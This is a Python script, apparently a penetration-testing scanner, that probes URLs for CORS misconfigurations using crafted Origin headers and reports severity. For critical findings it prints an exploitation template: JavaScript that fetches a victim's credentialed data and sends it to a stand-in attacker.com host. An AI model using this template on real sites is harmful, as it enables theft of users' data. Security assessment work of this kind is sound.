#!/usr/bin/env python3
"""
CORS Misconfiguration Scanner

Description:
    Tests CORS configuration for a list of URLs by sending various
    Origin headers and analyzing Access-Control-Allow-Origin responses.
    Detects reflected origins, null origin acceptance, subdomain
    wildcards, prefix-based matching, and credential exposure.

Usage:
    python cors-scanner.py -u https://target.com/api/endpoint
    python cors-scanner.py -i urls.txt -o cors_report.txt
    python cors-scanner.py -u https://api.target.com --threads 10

Related KB Article:
    webapp-kb/04-configuration/cors-misconfigurations.md
"""

import argparse
import sys
from urllib.parse import urlparse
import requests
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Severity levels
CRITICAL = "CRITICAL"
HIGH = "HIGH"
MEDIUM = "MEDIUM"
LOW = "LOW"
INFO = "INFO"


def generate_origin_tests(target_url):
    """Generate a list of malicious Origin headers to test.

    Args:
        target_url: The target URL being tested

    Returns:
        List of (test_name, origin_value, severity_if_reflected) tuples
    """
    parsed = urlparse(target_url)
    domain = parsed.hostname or ""
    scheme = parsed.scheme or "https"
    base_origin = "%s://%s" % (scheme, domain)

    # Extract root domain (simple heuristic)
    parts = domain.split(".")
    if len(parts) >= 2:
        root_domain = ".".join(parts[-2:])
    else:
        root_domain = domain

    tests = [
        # Reflected origin (exact reflection)
        ("Reflected Origin",
         "https://evil.com", CRITICAL),

        # Null origin (sandboxed iframes, data: URIs)
        ("Null Origin",
         "null", HIGH),

        # Subdomain matching (attacker-controlled subdomain)
        ("Arbitrary Subdomain",
         "%s://evil.%s" % (scheme, root_domain), HIGH),

        # Prefix matching bypass
        ("Prefix Match Bypass",
         "%s://%s.evil.com" % (scheme, domain), HIGH),

        # Suffix matching bypass
        ("Suffix Match Bypass",
         "%s://evil%s" % (scheme, domain), MEDIUM),

        # Different scheme
        ("HTTP Downgrade",
         "http://%s" % domain, MEDIUM),

        # Special characters in origin
        ("Underscore Subdomain",
         "%s://evil_%s" % (scheme, root_domain), MEDIUM),

        # Backtick bypass (browser-specific)
        ("Backtick Bypass",
         "%s://evil.com`%s" % (scheme, domain), LOW),

        # Third-party trusted origins
        ("Third-party Origin (jsbin)",
         "https://jsbin.com", LOW),

        # Wildcard check (send legitimate origin to see if * is returned)
        ("Wildcard Check",
         base_origin, INFO),
    ]

    return tests


def test_cors(url, origin, timeout, headers):
    """Send a request with a specific Origin header and analyze the response.

    Args:
        url: Target URL
        origin: Origin header value to send
        timeout: Request timeout
        headers: Additional request headers

    Returns:
        Dict with CORS response details
    """
    req_headers = dict(headers)
    req_headers["Origin"] = origin

    try:
        resp = requests.get(url, headers=req_headers, timeout=timeout,
                            verify=False, allow_redirects=False)

        acao = resp.headers.get("Access-Control-Allow-Origin", "")
        acac = resp.headers.get("Access-Control-Allow-Credentials", "")
        acam = resp.headers.get("Access-Control-Allow-Methods", "")
        acah = resp.headers.get("Access-Control-Allow-Headers", "")
        aceh = resp.headers.get("Access-Control-Expose-Headers", "")

        return {
            "status": resp.status_code,
            "acao": acao,
            "acac": acac.lower() == "true",
            "acam": acam,
            "acah": acah,
            "aceh": aceh,
        }
    except requests.RequestException as e:
        return {"error": str(e)}


def analyze_cors_result(test_name, origin, severity, result):
    """Analyze a CORS test result and determine if it's a vulnerability.

    Args:
        test_name: Name of the test
        origin: Origin value that was sent
        severity: Expected severity if vulnerable
        result: Response dict from test_cors

    Returns:
        Finding dict or None if not vulnerable
    """
    if "error" in result:
        return None

    acao = result["acao"]
    acac = result["acac"]

    if not acao:
        return None

    finding = None

    # Check if our origin was reflected
    if acao == origin or acao == "null" and origin == "null":
        finding = {
            "test": test_name,
            "origin": origin,
            "acao": acao,
            "credentials": acac,
            "severity": severity,
        }
    # Wildcard with credentials is a misconfiguration
    elif acao == "*":
        if test_name == "Wildcard Check":
            finding = {
                "test": "Wildcard ACAO",
                "origin": origin,
                "acao": "*",
                "credentials": acac,
                "severity": MEDIUM if not acac else CRITICAL,
            }

    # Credentials with reflected origin is always critical
    if finding and acac:
        finding["severity"] = CRITICAL
        finding["note"] = "Credentials allowed - full exploitation possible"

    return finding


def scan_url(url, timeout, headers):
    """Run all CORS tests against a single URL.

    Args:
        url: Target URL
        timeout: Request timeout
        headers: Additional request headers

    Returns:
        List of finding dicts
    """
    tests = generate_origin_tests(url)
    findings = []

    for test_name, origin, severity in tests:
        result = test_cors(url, origin, timeout, headers)
        finding = analyze_cors_result(test_name, origin, severity, result)
        if finding:
            finding["url"] = url
            findings.append(finding)

    return findings


def print_findings(findings, output):
    """Print findings in a formatted report.

    Args:
        findings: List of finding dicts
        output: File-like output object
    """
    if not findings:
        output.write("[-] No CORS misconfigurations detected\n")
        return

    # Sort by severity
    severity_order = {CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3, INFO: 4}
    findings.sort(key=lambda f: severity_order.get(f["severity"], 5))

    output.write("[+] Found %d CORS misconfiguration(s):\n\n" % len(findings))

    for i, f in enumerate(findings, 1):
        output.write("  %d. [%s] %s\n" % (i, f["severity"], f["test"]))
        output.write("     URL:         %s\n" % f["url"])
        output.write("     Origin Sent: %s\n" % f["origin"])
        output.write("     ACAO:        %s\n" % f["acao"])
        output.write("     Credentials: %s\n" % ("Yes" if f["credentials"] else "No"))
        if f.get("note"):
            output.write("     Note:        %s\n" % f["note"])
        output.write("\n")

    # Exploitation guidance
    critical = [f for f in findings if f["severity"] == CRITICAL]
    if critical:
        output.write("[Exploitation]\n")
        output.write("  Craft a page on the reflected origin with:\n")
        output.write("    var xhr = new XMLHttpRequest();\n")
        output.write("    xhr.open('GET', '%s', true);\n" % critical[0]["url"])
        output.write("    xhr.withCredentials = true;\n")
        output.write("    xhr.onload = function() {\n")
        output.write("      // xhr.responseText contains the victim's data\n")
        output.write("      fetch('https://attacker.com/log?d=' + btoa(xhr.responseText));\n")
        output.write("    };\n")
        output.write("    xhr.send();\n\n")


def main():
    parser = argparse.ArgumentParser(description="CORS Misconfiguration Scanner")
    parser.add_argument("-u", "--url", default=None,
                        help="Single URL to test")
    parser.add_argument("-i", "--input", default=None,
                        help="File with URLs (one per line)")
    parser.add_argument("-o", "--output", default=None,
                        help="Output file (default: stdout)")
    parser.add_argument("-H", "--header", action="append", default=[],
                        help="Custom header (repeatable)")
    parser.add_argument("--threads", type=int, default=5,
                        help="Concurrent threads for multi-URL scanning")
    parser.add_argument("--timeout", type=int, default=10,
                        help="Request timeout in seconds")

    args = parser.parse_args()

    urls = []
    if args.url:
        urls.append(args.url)
    if args.input:
        with open(args.input, "r") as f:
            urls.extend(line.strip() for line in f if line.strip())

    if not urls:
        print("[!] Provide -u URL or -i file", file=sys.stderr)
        sys.exit(1)

    headers = {"User-Agent": "Mozilla/5.0 (CORSScanner/1.0)"}
    for h in args.header:
        key, value = h.split(":", 1)
        headers[key.strip()] = value.strip()

    all_findings = []
    print("[*] Scanning %d URL(s) for CORS misconfigurations" % len(urls), file=sys.stderr)

    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {executor.submit(scan_url, url, args.timeout, headers): url for url in urls}
        for future in as_completed(futures):
            url = futures[future]
            try:
                findings = future.result()
                all_findings.extend(findings)
                if findings:
                    print("[+] %s - %d finding(s)" % (url, len(findings)), file=sys.stderr)
                else:
                    print("[-] %s - clean" % url, file=sys.stderr)
            except Exception as e:
                print("[!] %s - error: %s" % (url, e), file=sys.stderr)

    output = open(args.output, "w") if args.output else sys.stdout
    try:
        print_findings(all_findings, output)
    finally:
        if args.output:
            output.close()

    print("[*] Scan complete. %d total finding(s)" % len(all_findings), file=sys.stderr)


if __name__ == "__main__":
    main()
